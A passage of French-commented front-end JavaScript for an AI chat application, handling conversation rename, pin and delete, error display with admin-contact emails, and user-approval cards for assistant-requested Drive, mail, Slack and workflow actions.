        const span = document.createElement('span');
        span.className   = 'conv-title';
        span.textContent = text;
        input.replaceWith(span);
        item.classList.remove('is-editing');
    };

    const commit = async () => {
        if (done) return;
        const next = input.value.trim();
        if (next === '' || next === currentTitle) {
            restore(currentTitle);
            return;
        }
        try {
            const fd = new FormData();
            fd.append('title', next);
            const res = await fetch(`/chat/${id}/rename`, {
                method: 'POST',
                headers: { 'X-CSRF-Token': csrfToken, 'Accept': 'application/json' },
                body: fd,
            });
            const data = await res.json().catch(() => ({}));
            if (!res.ok || data.error) {
                showToast(data.error || t('Renommage impossible'), 'error');
                restore(currentTitle);
                return;
            }
            restore(data.title || next);
            // Si conversation active : mettre à jour le <title> du document
            if (String(convId()) === String(id)) {
                document.title = data.title || next;
            }
        } catch {
            showToast(t('Renommage impossible'), 'error');
            restore(currentTitle);
        }
    };

    input.addEventListener('keydown', (e) => {
        if (e.key === 'Enter')   { e.preventDefault(); commit(); }
        if (e.key === 'Escape')  { e.preventDefault(); restore(currentTitle); }
    });
    input.addEventListener('blur', commit);
    // Empêche la navigation SPA quand on clique dans l'input.
    input.addEventListener('click', (e) => { e.preventDefault(); e.stopPropagation(); });
}

// ---- Épingler / Désépingler ----
async function togglePinConv(item, id) {
    closeConvMenu();
    try {
        const res  = await fetch(`/chat/${id}/pin`, {
            method: 'POST',
            headers: { 'X-CSRF-Token': csrfToken, 'Accept': 'application/json' },
        });
        const data = await res.json().catch(() => ({}));
        if (!res.ok) {
            showToast(data.message || data.error || t('Action impossible'), 'error');
            return;
        }
        // Mise à jour DOM : flag + icône sur TOUTES les copies de la conversation
        // (historique et résultats de recherche), puis l'historique se regroupe
        // (épinglées en tête). L'item n'est plus un enfant direct de la liste :
        // il vit dans son groupe.
        const pinned = !!data.pinned;
        document.querySelectorAll(`.conv-item[data-id="${String(id)}"]`).forEach(el => {
            el.dataset.pinned = pinned ? '1' : '0';
            el.classList.toggle('is-pinned', pinned);
            const existingIcon = el.querySelector('.conv-pin-icon');
            if (pinned && !existingIcon) {
                // Après le marqueur de la ligne (un seul : horloge, workflow,
                // couleur d'assistant ou anneau neutre), comme dans les gabarits.
                const marker = el.querySelector('.conv-scheduled-icon, .conv-workflow-icon, .conv-color-bar, .conv-plain-dot');
                const tmp = document.createElement('span');
                tmp.innerHTML = PIN_ICON_SVG;
                const iconNode = tmp.firstChild;
                if (marker) marker.after(iconNode);
                else el.prepend(iconNode);
            } else if (!pinned && existingIcon) {
                existingIcon.remove();
            }
        });
        regroupConvList(document.getElementById('convList'));
    } catch {
        showToast(t('Action impossible'), 'error');
    }
}

// Range l'historique : Épinglées en tête, puis l'en-tête « Historique » et une
// période par groupe (Aujourd'hui, Hier, 7 derniers jours…), chacune repliable.
// SOURCE UNIQUE : sidebar-sections.js (partagé avec le volet des pages
// d'espace), chargé juste après #convList. Rejouable à volonté (ajout,
// suppression, épinglage).
function regroupConvList(list) {
    if (list && window.MiaSidebarSections) window.MiaSidebarSections.regroup(list);
}
// Alias rétro-compat (anciens appels).
function reorderConvList(list) { regroupConvList(list); }

// ---- Suppression avec modale de confirmation ----
const deleteModal       = document.getElementById('convDeleteModal');
const deleteModalTitle  = document.getElementById('convDeleteTitle');
const deleteModalOk     = document.getElementById('convDeleteConfirm');
const deleteModalCancel = document.getElementById('convDeleteCancel');
let deleteModalCtx      = null; // { id, item }

function openDeleteModal(item, id) {
    closeConvMenu();
    if (!deleteModal) return;
    deleteModalCtx = { id, item };
    if (deleteModalTitle) {
        deleteModalTitle.textContent = item.querySelector('.conv-title')?.textContent || 'Conversation';
    }
    deleteModal.style.display = 'flex';
    setTimeout(() => deleteModalOk?.focus(), 0);
}
function closeDeleteModal() {
    if (deleteModal) deleteModal.style.display = 'none';
    deleteModalCtx = null;
}
deleteModalCancel?.addEventListener('click', closeDeleteModal);
deleteModal?.addEventListener('click', (e) => { if (e.target === deleteModal) closeDeleteModal(); });
document.addEventListener('keydown', (e) => {
    if (e.key === 'Escape' && deleteModal?.style.display === 'flex') closeDeleteModal();
});
deleteModalOk?.addEventListener('click', async () => {
    if (!deleteModalCtx) return;
    const { id } = deleteModalCtx;
    closeDeleteModal();
    try {
        await fetch(`/chat/${id}/delete`, { method: 'POST', headers: { 'X-CSRF-Token': csrfToken } });
        activeStreams.delete(String(id));
        if (String(convId()) === String(id)) {
            window.location.href = '/';
            return;
        }
        document.querySelectorAll(`.conv-item[data-id="${id}"]`).forEach(el => el.remove());
        regroupConvList(document.getElementById('convList'));
    } catch {
        showToast(t('Suppression impossible'), 'error');
    }
});

// Actions du menu
convMenu?.addEventListener('click', (e) => {
    const action = e.target.closest('[data-action]')?.dataset.action;
    if (!action || !convMenuTargetEl || !convMenuTargetId) return;
    const id   = convMenuTargetId;
    const item = convMenuTargetEl;
    if (action === 'rename') startRename(item, id);
    else if (action === 'pin') togglePinConv(item, id);
    else if (action === 'delete') openDeleteModal(item, id);
});

// =========================================================
// INTERCEPTION DES CLICS SIDEBAR (navigation SPA + menu)
// =========================================================
async function handleConvListClick(e) {
    // ---- Menu 3-points ----
    const menuBtn = e.target.closest('[data-conv-menu]');
    if (menuBtn) {
        e.preventDefault();
        e.stopPropagation();
        const alreadyOpen = menuBtn.getAttribute('aria-expanded') === 'true';
        closeConvMenu();
        if (!alreadyOpen) openConvMenu(menuBtn);
        return;
    }

    // ---- Édition inline en cours : ne pas naviguer ----
    if (e.target.closest('.conv-title-edit')) {
        e.preventDefault();
        return;
    }

    // ---- Navigation SPA ----
    const item = e.target.closest('.conv-item');
    if (!item || !item.dataset.id) return;
    e.preventDefault();
    // Si l'item est en édition (renommage), ne pas naviguer.
    if (item.classList.contains('is-editing')) return;
    switchConversation(item.dataset.id);
}
document.getElementById('convList')?.addEventListener('click', handleConvListClick);
// Regroupe l'historique par dates au chargement initial.
regroupConvList(document.getElementById('convList'));

// La recherche (titres et contenu des conversations, mais aussi pages et
// actions) vit dans la palette « Rechercher ou aller à… » :
// command-palette.js, ouverte par ⌘K / Ctrl+K ou par le bouton du volet.

// Navigation navigateur (boutons précédent / suivant)
window.addEventListener('popstate', e => {
    const match = location.pathname.match(/\/chat\/(\d+)/);
    if (match) {
        switchConversation(match[1]);
    } else {
        window.location.href = '/';
    }
});

// =========================================================
// BLOC D'ERREUR API (rendu propre et élégant en conversation)
// =========================================================

/**
 * Un message assistant est une erreur API si son texte commence par ⚠
 * (préfixe posé par le serveur pour les erreurs LLM/outils image/vidéo/HTML).
 * Permet de re-rendre proprement une erreur au rechargement de la conversation.
 */
function looksLikeErrorMessage(text) {
    return /^\s*⚠/.test(String(text || ''));
}

/**
 * Construit la charge utile d'erreur d'un texte ⚠ persisté.
 *
 * Le serveur écrit « ⚠️ Titre », une ligne vide, puis le message
 * (LlmErrorPresenter::toPlainText) : le titre nomme la cause — « Crédit épuisé
 * chez OpenAI », « Trop de contenu pour ce modèle » — et doit survivre au
 * rechargement. Un seul paragraphe (échec d'une action de connecteur, message
 * écrit avant cette forme) = message seul, sous le titre générique.
 */
function errorPayloadFromText(text) {
    const body = String(text || '').replace(/^\s*⚠️?\s*/, '').trim();
    const parts = body.match(/^([^\n]{1,120})\n\s*\n([\s\S]+)$/);
    if (parts) {
        const title = parts[1].trim();
        const known = knownErrorTitleKind(title);
        return {
            kind: known || 'generic',
            title: title,
            message: parts[2].trim(),
            // Seul un titre du présentateur d'erreurs dit une cause côté
            // fournisseur : l'échec d'une action de connecteur, par exemple,
            // ne se règle pas en prévenant un administrateur.
            contact_admin: known !== null && errorContactKinds().includes(known),
        };
    }
    return {
        kind: 'generic',
        title: t('Une erreur est survenue'),
        message: body || t('Réessayez dans un instant.'),
    };
}

/**
 * Genre d'une erreur relue, d'après son titre. Le genre n'est pas enregistré
 * avec le message ; le serveur fournit la table de ses titres, dans toutes les
 * langues (window.LLM_ERROR_TITLES, les plus longs d'abord). C'est lui qui rend
 * à l'encadré son ton : ambre en direct, il ne doit pas redevenir rouge à la
 * relecture.
 */
function errorKindFromTitle(title) {
    return knownErrorTitleKind(title) || 'generic';
}

/** Genre d'un titre du présentateur d'erreurs, null pour un titre inconnu. */
function knownErrorTitleKind(title) {
    const table = window.LLM_ERROR_TITLES || {};
    for (const prefix of Object.keys(table)) {
        if (String(title).startsWith(prefix)) return table[prefix];
    }
    return null;
}

/** Genres où l'encadré propose de prévenir un administrateur (LlmErrorPresenter::CONTACT_KINDS). */
function errorContactKinds() {
    const actions = window.LLM_ERROR_ACTIONS || {};
    return Array.isArray(actions.contact) ? actions.contact : [];
}

/**
 * Annonce la bascule sur le LLM de secours. `reason` est le titre de la panne,
 * déjà traduit par le serveur (« Service surchargé », « Crédit épuisé chez
 * OpenAI ») : l'utilisateur sait POURQUOI son modèle n'a pas répondu. La même
 * information reste dans la trace d'actions au-dessus de la réponse.
 */
function announceLlmFallback(fb) {
    if (!fb) return;
    showToast(
        t('Bascule sur le LLM de secours : ') + (fb.from_label || fb.from) +
        ' → ' + (fb.to_label || fb.to) + (fb.reason ? ' (' + fb.reason + ')' : ''),
        'warning'
    );
}

/** Texte brut d'un bloc d'erreur (copie, data-raw) — même forme que le texte persisté. */
function errorPlainText(payload) {
    const p = payload || {};
    const title = String(p.title || '').trim();
    const message = String(p.message || '').trim();
    return '⚠️ ' + (title && message ? title + '\n\n' + message : (message || title));
}

/** HTML du bloc d'erreur (icône + titre + message), rendu dans la bulle assistant. */
function buildErrorBlockHtml(payload) {
    const p = payload || {};
    const title = escHtml(p.title || t('Une erreur est survenue'));
    const message = escHtml(p.message || t('Réessayez dans un instant.'));
    const kind = escHtml(p.kind || 'generic');
    return `<div class="msg-error" data-kind="${kind}" role="alert">
        <svg class="msg-error-icon" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M10.29 3.86 1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/><line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/></svg>
        <div class="msg-error-body">
            <div class="msg-error-title">${title}</div>
            <div class="msg-error-text">${message}</div>
            ${errorActionsHtml(p)}
        </div>
    </div>`;
}

// ---- « Prévenir un administrateur » (encadré d'erreur) ----
// Une panne qui ne se règle pas depuis la conversation (crédit épuisé chez le
// fournisseur, clé refusée, modèle retiré, incident qui dure) : l'encadré
// propose d'écrire à un administrateur — LES administrateurs de l'instance,
// nommés (window.ADMIN_CONTACTS), avec un message déjà rédigé. « Contactez un
// administrateur » seul ne dit pas QUI, et c'est souvent la première fois que
// la personne lit ce genre de message. Un administrateur voit à la place le
// lien de la page où régler la cause. Rien de tout cela pour une erreur que
// l'utilisateur règle lui-même (trop de contenu, pièce jointe, filtre).

let errorContactSeq = 0;

const ERROR_ICON_MAIL = '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><rect x="2" y="4" width="20" height="16" rx="2"/><path d="m22 7-10 6L2 7"/></svg>';
const ERROR_ICON_GEAR = '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><circle cx="12" cy="12" r="3"/><path d="M19.4 15a1.65 1.65 0 0 0 .33 1.82l.06.06a2 2 0 1 1-2.83 2.83l-.06-.06a1.65 1.65 0 0 0-1.82-.33 1.65 1.65 0 0 0-1 1.51V21a2 2 0 0 1-4 0v-.09A1.65 1.65 0 0 0 9 19.4a1.65 1.65 0 0 0-1.82.33l-.06.06a2 2 0 1 1-2.83-2.83l.06-.06A1.65 1.65 0 0 0 4.68 15a1.65 1.65 0 0 0-1.51-1H3a2 2 0 0 1 0-4h.09A1.65 1.65 0 0 0 4.6 9a1.65 1.65 0 0 0-.33-1.82l-.06-.06a2 2 0 1 1 2.83-2.83l.06.06A1.65 1.65 0 0 0 9 4.68a1.65 1.65 0 0 0 1-1.51V3a2 2 0 0 1 4 0v.09a1.65 1.65 0 0 0 1 1.51 1.65 1.65 0 0 0 1.82-.33l.06-.06a2 2 0 1 1 2.83 2.83l-.06.06A1.65 1.65 0 0 0 19.4 9a1.65 1.65 0 0 0 1.51 1H21a2 2 0 0 1 0 4h-.09a1.65 1.65 0 0 0-1.51 1z"/></svg>';
const ERROR_ICON_CHEVRON = '<svg class="msg-error-chevron" width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><polyline points="6 9 12 15 18 9"/></svg>';
const ERROR_ICON_COPY = '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><rect x="9" y="9" width="13" height="13" rx="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>';

/** Actions de l'encadré : bouton « Prévenir un administrateur », ou lien de réglage pour un administrateur. */
function errorActionsHtml(p) {
    if (!p || p.contact_admin !== true) return '';
    const kind = String(p.kind || 'generic');
    if (window.IS_ADMIN) {
        const fix = ((window.LLM_ERROR_ACTIONS || {}).fix || {})[kind];
        if (!fix || !fix.url) return '';
        return `<div class="msg-error-actions">
            <a class="msg-error-btn" href="${escAttr(fix.url)}">${ERROR_ICON_GEAR}<span>${escHtml(t(fix.label))}</span></a>
        </div>`;
    }
    const id = 'msgErrorContacts' + (++errorContactSeq);
    return `<div class="msg-error-actions">
            <button type="button" class="msg-error-btn" data-error-contact aria-expanded="false" aria-controls="${id}">${ERROR_ICON_MAIL}<span>${escHtml(t('Prévenir un administrateur'))}</span>${ERROR_ICON_CHEVRON}</button>
        </div>
        <div class="msg-error-contacts" id="${id}" data-error-title="${escAttr(p.title || '')}" data-error-message="${escAttr(p.message || '')}" hidden></div>`;
}

/** Message prêt à envoyer (corps du courriel, ou texte copié). */
function errorReportText(title, message, name) {
    const app = String(window.APP_NAME || 'MIA');
    const date = new Date().toLocaleString(document.documentElement.lang || undefined, { dateStyle: 'long', timeStyle: 'short' });
    return [
        name ? t('Bonjour {nom},', { nom: name }) : t('Bonjour,'),
        '',
        t('En utilisant {app}, je reçois ce message :', { app }),
        '',
        title,
        message,
        '',
        t('Constaté le {date}.', { date }),
        t('Merci de votre aide !'),
    ].join('\n');
}

/** Contenu du panneau, construit à l'ouverture : la date du message est celle du signalement. */
function fillErrorContacts(panel) {
    const title = panel.dataset.errorTitle || '';
    const message = panel.dataset.errorMessage || '';
    const app = String(window.APP_NAME || 'MIA');
    const subject = t('{app} — {titre}', { app, titre: title });
    const contacts = Array.isArray(window.ADMIN_CONTACTS) ? window.ADMIN_CONTACTS : [];
    const items = contacts.map((c) => {
        const name = String(c.name || c.email || '');
        const email = String(c.email || '');
        const prenom = name.split(/\s+/)[0] || '';
        const href = 'mailto:' + encodeURIComponent(email).replace(/%40/g, '@')
            + '?subject=' + encodeURIComponent(subject)
            + '&body=' + encodeURIComponent(errorReportText(title, message, prenom));
        return `<li><a class="msg-error-contact" href="${escAttr(href)}">
            <span class="msg-error-contact-initial" aria-hidden="true">${escHtml((name.trim()[0] || '?').toUpperCase())}</span>
            <span class="msg-error-contact-id"><span class="msg-error-contact-name">${escHtml(name)}</span><span class="msg-error-contact-mail">${escHtml(email)}</span></span>
            ${ERROR_ICON_MAIL}
        </a></li>`;
    }).join('');
    const intro = contacts.length > 1
        ? t('Écrivez à l\'un des administrateurs : le message est déjà rédigé.')
        : (contacts.length === 1
            ? t('Écrivez à l\'administrateur : le message est déjà rédigé.')
            : t('Transmettez ce message à la personne qui gère {app} dans votre organisation.', { app }));
    panel.innerHTML = `<p class="msg-error-contacts-intro">${escHtml(intro)}</p>
        ${items ? `<ul class="msg-error-contacts-list">${items}</ul>` : ''}
        <button type="button" class="msg-error-btn msg-error-btn--quiet" data-error-copy>${ERROR_ICON_COPY}<span>${escHtml(t('Copier le message'))}</span></button>`;
}

document.addEventListener('click', async (e) => {
    const toggle = e.target.closest('[data-error-contact]');
    if (toggle) {
        const panel = document.getElementById(toggle.getAttribute('aria-controls') || '');
        if (!panel) return;
        const open = panel.hidden;
        if (open) fillErrorContacts(panel);
        panel.hidden = !open;
        toggle.setAttribute('aria-expanded', open ? 'true' : 'false');
        if (open) panel.querySelector('a, button')?.focus({ preventScroll: true });
        return;
    }
    const copy = e.target.closest('[data-error-copy]');
    if (copy) {
        const panel = copy.closest('.msg-error-contacts');
        if (!panel) return;
        try {
            await navigator.clipboard.writeText(errorReportText(panel.dataset.errorTitle || '', panel.dataset.errorMessage || '', ''));
            showToast(t('Message copié : collez-le dans un courriel ou une messagerie.'), 'success');
        } catch (_err) {
            showToast(t('Impossible de copier le message.'), 'error');
        }
    }
});

/**
 * Rend un bloc d'erreur dans un élément .msg-content (live).
 * `payload` = charge utile SSE `llm_error` (kind/title/message). Conserve un
 * texte propre dans data-raw pour la copie et le rechargement.
 */
function renderInlineError(contentEl, payload) {
    if (!contentEl) return;
    const p = payload || { title: t('Une erreur est survenue'), message: t('Réessayez dans un instant.') };
    window.MiaStream.stop(contentEl);
    contentEl.__streamRenderFinalized = true;
    contentEl.classList.remove('streaming');
    contentEl.querySelector('.stream-phase')?.remove();
    contentEl.dataset.errorPayload = JSON.stringify(p);
    contentEl.dataset.errorBlock = '1';
    contentEl.dataset.raw = errorPlainText(p);
    let md = contentEl.querySelector('.md-render');
    if (!md) {
        md = document.createElement('span');
        md.className = 'md-render';
        contentEl.appendChild(md);
    }
    md.innerHTML = buildErrorBlockHtml(p);
    refreshAssistantActions(contentEl.closest('.message'));
    scrollBottom();
}

/**
 * Carte d'approbation d'une écriture Google Drive demandée par l'assistant.
 * Rien n'est exécuté tant que l'utilisateur n'a pas cliqué « Approuver » :
 * la carte détaille l'action, le fichier visé et les impacts exacts, puis
 * affiche le résultat (ou l'annulation / l'échec) à la place des boutons.
 * data = {id, action, fichier, url, impacts[], apercu} (payload drive_confirm).
 */
function renderDriveConfirmCard(target, data) {
    if (!target || !data || !data.id) return;
    // Un brouillon d'email (Gmail, Outlook) a sa carte de RELECTURE : le
    // message en entier, modifiable et améliorable (bloc `mail` du payload,
    // cf. MailDraftReview côté serveur).
    if (data.mail && typeof data.mail === 'object') {
        return renderMailDraftCard(target, data);
    }
    // Un message Slack a la sienne : le texte entier tel que Slack l'affichera,
    // modifiable et améliorable, publié d'un clic (bloc `slack`, cf.
    // SlackDraftReview côté serveur).
    if (data.slack && typeof data.slack === 'object') {
        return renderSlackDraftCard(target, data);
    }
    const card = document.createElement('div');
    card.className = 'drive-confirm-card';
    card.dataset.actionId = String(data.id);
    const fileHtml = data.url
        ? `<a href="${escAttr(String(data.url))}" target="_blank" rel="noopener">${escHtml(String(data.fichier || ''))}</a>`
        : escHtml(String(data.fichier || ''));
    const impacts = (data.impacts || []).map(impact => `<li>${escHtml(String(impact))}</li>`).join('');
    // Titre de l'aperçu dépliable : « Prompt système » pour un assistant.
    const apercuTitle = String(data.apercu_titre || 'Aperçu du contenu');
    const apercu = data.apercu
        ? `<details class="drive-confirm-apercu"><summary>${escHtml(apercuTitle)}</summary><pre>${escHtml(String(data.apercu))}</pre></details>`
        : '';
    // Icône du connecteur portée par le payload (Gmail…) — fallback Drive
    // pour les cartes déposées avant l'arrivée de la clé `icone`.
    const cardIcon = String(data.icone || '/assets/img/google-drive.svg');
    // « Ajuster » : le formulaire pré-rempli depuis CETTE carte — on corrige
    // le rythme d'une tâche ou la configuration d'un assistant avant de
    // valider. `true` = tâche programmée (cartes d'avant), une adresse = la
    // fiche visée (même origine seulement).
    const adjustBase = (typeof data.ajuster === 'string' && /^\/[^\/\\]/.test(data.ajuster)) ? data.ajuster : '';
    const adjustLink = data.ajuster
        ? `<a class="drive-confirm-btn drive-confirm-adjust" href="${adjustBase
            ? escAttr(adjustBase + '?action=' + encodeURIComponent(String(data.id)))
            : `/settings/schedules/new?action=${encodeURIComponent(String(data.id))}`}">${escHtml(t('Ajuster'))}</a>`
        : '';
    // Visuel d'un assistant proposé : son avatar, sinon la pastille de sa
    // couleur avec son initiale — à la place de l'icône de fichier.
    const visual = data.visuel && typeof data.visuel === 'object' ? data.visuel : null;
    const visualColor = visual && /^#[0-9a-f]{6}$/i.test(String(visual.couleur || '')) ? String(visual.couleur) : '';
    const visualImage = visual && /^\/assets\/img\/[A-Za-z0-9._\/%-]+$/.test(String(visual.image || '')) ? String(visual.image) : '';
    const fileIcon = visual
        ? `<span class="drive-confirm-visual"${visualColor ? ` style="--visual-color:${escAttr(visualColor)}"` : ''}>`
            + (visualImage ? `<img src="${escAttr(visualImage)}" alt="">` : `<span>${escHtml(String(visual.initiale || '?'))}</span>`)
            + `</span>`
        : '📄';
    card.innerHTML = `
        <div class="drive-confirm-head">
            <img src="${escAttr(cardIcon)}" alt="" width="18" height="18">
            <div>
                <div class="drive-confirm-title">${escHtml(String(data.action || 'Action'))}</div>
                <div class="drive-confirm-sub">${escHtml(t('Votre approbation est requise — rien ne sera fait sans elle.'))}</div>
            </div>
        </div>
        <div class="drive-confirm-file${visual ? ' has-visual' : ''}">${fileIcon} ${fileHtml}</div>
        <ul class="drive-confirm-impacts">${impacts}</ul>
        ${workflowRailHtml(data.rail)}
        ${changeGridHtml(data.grille)}
        ${apercu}
        ${provenanceHtml(data)}
        ${voiceHintHtml(t('À la voix : « approuver » ou « annuler ».'))}
        <div class="drive-confirm-actions">
            <button type="button" class="drive-confirm-btn drive-confirm-approve">${escHtml(t('Approuver'))}</button>
            ${adjustLink}
            <button type="button" class="drive-confirm-btn drive-confirm-cancel">${escHtml(t('Annuler'))}</button>
        </div>
        ${workflowCardExtrasHtml(data)}
        <div class="drive-confirm-status" hidden></div>`;
    card.querySelector('.drive-confirm-approve').addEventListener('click', async () => {
        const issue = await resolveDriveAction(card, 'approve');
        openCreatedWorkflow(card, issue);
    });
    card.querySelector('.drive-confirm-cancel').addEventListener('click', () => resolveDriveAction(card, 'cancel'));
    wireWorkflowCardExtras(card, data);
    target.appendChild(card);
    return card;
}

/**
 * Grille « avant / après » d'une carte d'approbation (modification d'une
 * table permanente, KbTableWrite::preview côté serveur) : quelques valeurs
 * qui changent, puis combien d'autres. Libellés et lignes viennent du
 * serveur, déjà traduits ; tout est échappé ici. Les deux dernières colonnes
 * sont lues comme « avant » puis « après ».
 */
function changeGridHtml(grid) {
    if (!grid || typeof grid !== 'object' || !Array.isArray(grid.lignes) || !grid.lignes.length) return '';
    const heads = Array.isArray(grid.colonnes) ? grid.colonnes : [];
    const width = heads.length;
    const head = heads.map((h) => `<th scope="col">${escHtml(String(h))}</th>`).join('');
    const rows = grid.lignes.slice(0, 12).map((line) => {
        const cells = (Array.isArray(line) ? line : []).slice(0, width || 6).map((cell, i, all) => {
            const cls = i === all.length - 1 ? ' class="is-after"' : (i === all.length - 2 ? ' class="is-before"' : '');
            return `<td${cls}>${escHtml(String(cell == null ? '' : cell))}</td>`;
        }).join('');
        return `<tr>${cells}</tr>`;
    }).join('');
    const more = grid.suite ? `<p class="drive-confirm-grid-more">${escHtml(String(grid.suite))}</p>` : '';
    return `<div class="drive-confirm-grid"><div class="drive-confirm-grid-scroll"><table>${head ? `<thead><tr>${head}</tr></thead>` : ''}<tbody>${rows}</tbody></table></div>${more}</div>`;
}

/**
 * Validation d'un workflow : la décision se prend DANS la discussion
 * (retour du 2026-11-04). En plus d'Approuver / Annuler, la carte porte ce
 * que seule la page de l'exécution permettait :
 *  - « Renvoyer avec une remarque » (l'étape est refaite avec la remarque) ;
 *  - « Prendre une autre voie » quand MIA hésite sur une décision.
 * Le bloc `wf` vient du serveur (WorkflowEngine::openGate / openRouteDoubt) ;
 * une carte d'avant n'en a pas et garde « Ajuster ».
 */
function workflowCardExtrasHtml(data) {
    const wf = data && typeof data.wf === 'object' ? data.wf : null;
    if (!wf || !Number(wf.run)) return '';
    if (wf.kind === 'route' && Array.isArray(wf.routes)) {
        const others = wf.routes.filter((r) => r && r.key && r.key !== wf.suggested);
        if (!others.length) return '';
        return `<div class="wf-card-extra"><span class="wf-card-extra-title">${escHtml(t('Prendre une autre voie :'))}</span><div class="wf-card-routes">`
            + others.map((r) => `<button type="button" class="drive-confirm-btn" data-wf-route="${escAttr(String(r.key))}">${escHtml(String(r.label || r.key))}</button>`).join('')
            + `</div></div>`;
    }
    if (wf.kind === 'gate' && wf.can_return) {
        return `<details class="wf-card-extra wf-card-return"><summary>${escHtml(t('Renvoyer avec une remarque'))}</summary>
            <textarea rows="3" maxlength="2000" placeholder="${escAttr(t('Ce qu’il faut changer : la remarque guide la nouvelle version.'))}"></textarea>
            <button type="button" class="drive-confirm-btn" data-wf-return>${escHtml(t('Renvoyer l’étape'))}</button></details>`;
    }
    return '';
}

function wireWorkflowCardExtras(card, data) {
    const wf = data && typeof data.wf === 'object' ? data.wf : null;
    if (!wf || !Number(wf.run)) return;
    const send = async (body, doneText) => {
        const statusEl = card.querySelector('.drive-confirm-status');
        card.querySelectorAll('button, textarea').forEach((b) => { b.disabled = true; });
        const fd = new FormData();
        Object.keys(body).forEach((k) => fd.append(k, body[k]));
        try {
            const res = await fetchWithSessionGuard(`/workflows/runs/${Number(wf.run)}/gate`, { method: 'POST', headers: { 'X-CSRF-Token': csrfToken, Accept: 'application/json' }, body: fd });
            const j = await res.json().catch(() => ({ ok: false }));
            if (!j.ok) {
                card.querySelectorAll('button, textarea').forEach((b) => { b.disabled = false; });
                if (statusEl) { statusEl.hidden = false; statusEl.textContent = j.error || t('Réseau indisponible — réessayez.'); }
                return;
            }
            card.classList.add('is-done');
            card.querySelector('.drive-confirm-actions')?.remove();
            card.querySelector('.wf-card-extra')?.remove();
            if (statusEl) { statusEl.hidden = false; statusEl.textContent = doneText; }
            try { window.dispatchEvent(new CustomEvent('mia:card-decided', { detail: { id: card.dataset.actionId || '' } })); } catch (_e) { /* best-effort */ }
            window.miaSyncConversation?.();
        } catch (err) {
            card.querySelectorAll('button, textarea').forEach((b) => { b.disabled = false; });
            if (err instanceof Error && err.message === 'SESSION_EXPIRED') return;
            if (statusEl) { statusEl.hidden = false; statusEl.textContent = t('Réseau indisponible — réessayez.'); }
        }
    };
    card.querySelectorAll('[data-wf-route]').forEach((b) => {
        b.addEventListener('click', () => send({ decision: 'route', route: b.getAttribute('data-wf-route') || '' },
            t('Voie choisie : « {voie} » — le workflow continue.', { voie: b.textContent || '' })));
    });
    const ret = card.querySelector('[data-wf-return]');
    if (ret) {
        ret.addEventListener('click', () => {
            const ta = card.querySelector('.wf-card-return textarea');
            const remark = (ta?.value || '').trim();
            if (!remark) { ta?.focus(); return; }
            send({ decision: 'return', remark }, t('Renvoyée à l’étape avec votre remarque : le workflow la refait.'));
        });
    }
}

/**
 * Workflow approuvé d'un clic sur SA carte : la personne arrive aussitôt
 * dans l'éditeur, sur le workflow réglé, pour l'ajuster (retour à la
 * conversation dans l'éditeur). Pas pendant une conversation vocale (elle
 * s'arrêterait), ni après « Tout approuver » (plusieurs actions d'un coup) :
 * le lien « Ouvrir dans l'éditeur » reste sur la carte.
 */
function openCreatedWorkflow(card, issue) {
    const url = card.dataset.workflowOpen || '';
    if (issue !== 'executed' || !/^\/workflows\/\d+\/edit(\?conv=\d+)?$/.test(url)) return;
    if (document.body.classList.contains('voice-chat-on')) return;
    const statusEl = card.querySelector('.drive-confirm-status');
    if (statusEl) {
        const note = document.createElement('span');
        note.className = 'drive-confirm-opening';
        note.textContent = t('Ouverture de l’éditeur…');
        statusEl.appendChild(note);
    }
    setTimeout(() => { window.location.assign(url); }, 450);
}

/**
 * Déroulé d'un workflow proposé par MIA (carte `creer_workflow`) : une ligne
 * par brique, de couleur de sa nature — les teintes du rail de l'éditeur.
 * Lignes calculées par le serveur (WorkflowDraft::railLines).
 */
function workflowRailHtml(rail) {
    if (!Array.isArray(rail) || !rail.length) return '';
    const kinds = ['start', 'step', 'action', 'create', 'condition', 'route', 'loop', 'gate', 'wait', 'notify', 'stop', 'call', 'end'];
    const items = rail.slice(0, 24).map((l) => {
        const kind = kinds.includes(String(l && l.kind)) ? String(l.kind) : 'step';
        const sub = l && l.sub ? `<small>${escHtml(String(l.sub))}</small>` : '';
        const review = l && l.review ? `<small class="is-review">${escHtml(t('puis vous relisez'))}</small>` : '';
        return `<li data-kind="${kind}"><span></span><div>${escHtml(String((l && l.title) || ''))}${sub}${review}</div></li>`;
    }).join('');
    return `<ol class="drive-confirm-rail" aria-label="${escAttr(t('Déroulé du workflow'))}">${items}</ol>`;
}

/**
 * Nouvelle conversation avec un assistant tout juste créé depuis une carte :
 * même requête que le choix d'un assistant dans la zone de saisie
 * (POST /chat/new), puis la page de la conversation.
 */
async function startConversationWithAssistant(profileId, btn) {
    if (!await ensureSessionActive()) return;
    if (btn) btn.disabled = true;
    const fd = new FormData();
    fd.append('profile_id', String(profileId));
    try {
        const res = await fetchWithSessionGuard('/chat/new', { method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd, redirect: 'follow' });
        window.location.href = res.url || '/';
    } catch (err) {
        if (btn) btn.disabled = false;
        if (err instanceof Error && err.message === 'SESSION_EXPIRED') return;
        showToast(t('Réseau indisponible — réessayez.'), 'error');
    }
}

/**
 * Première exécution d'une tâche tout juste programmée depuis une carte :
 * la route du bouton « Exécuter maintenant » de la liste des tâches (même
 * contrôles côté serveur : quota, tâche du compte), puis la conversation de
 * l'exécution, où la réponse s'écrit en direct.
 */
async function runScheduledTaskNow(taskId, btn) {
    if (!await ensureSessionActive()) return;
    if (btn) btn.disabled = true;
    try {
